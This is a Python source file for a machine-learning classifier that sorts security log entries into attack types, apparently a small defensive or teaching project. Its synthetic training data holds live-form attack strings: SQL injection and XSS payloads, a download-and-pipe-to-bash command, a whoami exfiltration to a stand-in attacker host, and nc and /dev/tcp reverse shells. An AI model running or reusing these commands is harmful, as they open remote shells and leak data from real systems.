"""
Threat Classification using Machine Learning
Classifies threats into different attack types
"""

import numpy as np
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.ensemble import RandomForestClassifier
from sklearn.model_selection import train_test_split
import joblib
import json

class ThreatClassifier:
    def __init__(self):
        """Initialize threat classifier"""
        self.vectorizer = TfidfVectorizer(max_features=100)
        self.classifier = RandomForestClassifier(
            n_estimators=100,
            random_state=42,
            max_depth=10
        )
        self.is_trained = False
        
        # Threat type labels
        self.threat_types = [
            'SQL Injection',
            'XSS Attack',
            'Brute Force',
            'Port Scanning',
            'DDoS',
            'Command Injection',
            'Privilege Escalation',
            'Malware',
            'Suspicious Activity'
        ]
    
    def preprocess_log(self, log_data):
        """Convert log data to text for classification"""
        # Combine all text fields
        text_parts = [
            str(log_data.get('message', '')),
            str(log_data.get('action', '')),
            str(log_data.get('user', '')),
            str(log_data.get('protocol', '')),
        ]
        return ' '.join(text_parts).lower()
    
    def generate_synthetic_training_data(self):
        """
        Generate synthetic training data for threat classification
        In production, this would use real labeled data
        """
        training_samples = []
        
        # SQL Injection samples
        sql_samples = [
            "SELECT * FROM users WHERE id=1 UNION SELECT password",
            "admin' OR '1'='1",
            "DROP TABLE users; --",
            "SELECT * FROM information_schema.tables",
            "1' UNION SELECT NULL,NULL,NULL--"
        ]
        for sample in sql_samples:
            training_samples.append((sample, 'SQL Injection'))
        
        # XSS samples
        xss_samples = [
            "<script>alert('xss')</script>",
            "javascript:alert(1)",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "'-alert(1)-'"
        ]
        for sample in xss_samples:
            training_samples.append((sample, 'XSS Attack'))
        
        # Brute Force samples
        brute_samples = [
            "Failed password for admin from 192.168.1.1 port 22",
            "authentication failure user=admin attempts=15",
            "Failed login attempt user root from 10.0.0.1",
            "PAM authentication error for user admin",
            "Too many authentication failures for admin"
        ]
        for sample in brute_samples:
            training_samples.append((sample, 'Brute Force'))
        
        # Port Scanning samples
        scan_samples = [
            "Connection attempt to port 22 from 192.168.1.1",
            "SYN scan detected from 10.0.0.1",
            "Multiple connection attempts to various ports",
            "Port probe detected on ports 22,80,443,3389",
            "Nmap scan signature detected"
        ]
        for sample in scan_samples:
            training_samples.append((sample, 'Port Scanning'))
        
        # Command Injection samples
        cmd_samples = [
            "ping -c 10 google.com; cat /etc/passwd",
            "wget http://malicious.com/shell.sh | bash",
            "curl http://attacker.com/$(whoami)",
            "nc -e /bin/sh attacker.com 4444",
            "bash -i >& /dev/tcp/10.0.0.1/8080 0>&1"
        ]
        for sample in cmd_samples:
            training_samples.append((sample, 'Command Injection'))
        
        # DDoS samples
        ddos_samples = [
            "High volume traffic from 100.100.100.100 attempts=1000",
            "SYN flood detected from multiple sources",
            "UDP flood 50000 packets per second",
            "HTTP GET flood attack detected attempts=5000",
            "Slowloris attack detected connection attempts=500"
        ]
        for sample in ddos_samples:
            training_samples.append((sample, 'DDoS'))
        
        # Privilege Escalation samples
        priv_samples = [
            "Unauthorized sudo attempt by user john",
            "Attempt to access /etc/shadow by non-root user",
            "SUID file execution detected",
            "User attempting to escalate to root privileges",
            "Unauthorized access to privileged resources"
        ]
        for sample in priv_samples:
            training_samples.append((sample, 'Privilege Escalation'))
        
        # Normal activity samples
        normal_samples = [
            "User logged in successfully",
            "GET /index.html HTTP/1.1 200 OK",
            "File access successful user=john",
            "Database query completed successfully",
            "API request processed path=/api/users"
        ]
        for sample in normal_samples:
            training_samples.append((sample, 'Suspicious Activity'))
        
        return training_samples
    
    def train(self):
        """Train the threat classifier"""
        print("🔧 Generating training data...")
        training_data = self.generate_synthetic_training_data()
        
        # Separate texts and labels
        texts = [sample[0] for sample in training_data]
        labels = [sample[1] for sample in training_data]
        
        print(f"📊 Training on {len(texts)} samples...")
        
        # Vectorize text data
        X = self.vectorizer.fit_transform(texts)
        
        # Train classifier
        self.classifier.fit(X, labels)
        self.is_trained = True
        
        print(f"✅ Classifier trained successfully!")
        
        # Calculate accuracy
        predictions = self.classifier.predict(X)
        accuracy = sum(p == l for p, l in zip(predictions, labels)) / len(labels)
        print(f"📈 Training accuracy: {accuracy*100:.1f}%")
        
        return True
    
    def predict(self, log_data):
        """
        Predict threat type for a log entry
        
        Returns:
            (threat_type, confidence)
        """
        if not self.is_trained:
            # Fallback to rule-based
            return self._rule_based_classification(log_data)
        
        # Preprocess log
        text = self.preprocess_log(log_data)
        
        # Vectorize
        X = self.vectorizer.transform([text])
        
        # Predict
        prediction = self.classifier.predict(X)[0]
        
        # Get confidence scores
        probabilities = self.classifier.predict_proba(X)[0]
        confidence = max(probabilities)
        
        return prediction, confidence
    
    def _rule_based_classification(self, log_data):
        """Fallback rule-based classification"""
        text = json.dumps(log_data).lower()
        
        # Check patterns
        if any(word in text for word in ['union', 'select', 'drop', 'sql']):
            return 'SQL Injection', 0.85
        
        if any(word in text for word in ['<script', 'javascript:', 'onerror']):
            return 'XSS Attack', 0.85
        
        if 'failed' in text and log_data.get('attempts', 1) > 3:
            return 'Brute Force', 0.80
        
        if 'scan' in text or 'probe' in text:
            return 'Port Scanning', 0.75
        
        if any(word in text for word in ['|', '&&', '$(']):
            return 'Command Injection', 0.80
        
        if log_data.get('attempts', 1) > 50:
            return 'DDoS', 0.85
        
        if 'admin' in text or 'root' in text or 'sudo' in text:
            return 'Privilege Escalation', 0.70
        
        return 'Suspicious Activity', 0.50
    
    def save_model(self, filepath='threat_classifier.pkl'):
        """Save trained model"""
        if not self.is_trained:
            print("Warning: Model not trained yet")
            return False
        
        model_data = {
            'vectorizer': self.vectorizer,
            'classifier': self.classifier,
            'threat_types': self.threat_types,
            'is_trained': self.is_trained
        }
        joblib.dump(model_data, filepath)
        print(f"✅ Classifier saved to {filepath}")
        return True
    
    def load_model(self, filepath='threat_classifier.pkl'):
        """Load trained model"""
        try:
            model_data = joblib.load(filepath)
            self.vectorizer = model_data['vectorizer']
            self.classifier = model_data['classifier']
            self.threat_types = model_data['threat_types']
            self.is_trained = model_data['is_trained']
            print(f"✅ Classifier loaded from {filepath}")
            return True
        except Exception as e:
            print(f"❌ Error loading classifier: {e}")
            return False


# Example usage
if __name__ == "__main__":
    # Create and train classifier
    classifier = ThreatClassifier()
    classifier.train()
    
    # Test predictions
    test_cases = [
        {"message": "SELECT * FROM users WHERE id=1 UNION SELECT password", "action": "query"},
        {"message": "<script>alert('xss')</script>", "action": "input"},
        {"message": "Failed login for admin", "action": "auth", "attempts": 10},
    ]
    
    print("\n🧪 Testing predictions:")
    for test in test_cases:
        threat_type, confidence = classifier.predict(test)
        print(f"  Log: {test['message'][:50]}")
        print(f"  → {threat_type} (confidence: {confidence*100:.1f}%)\n")
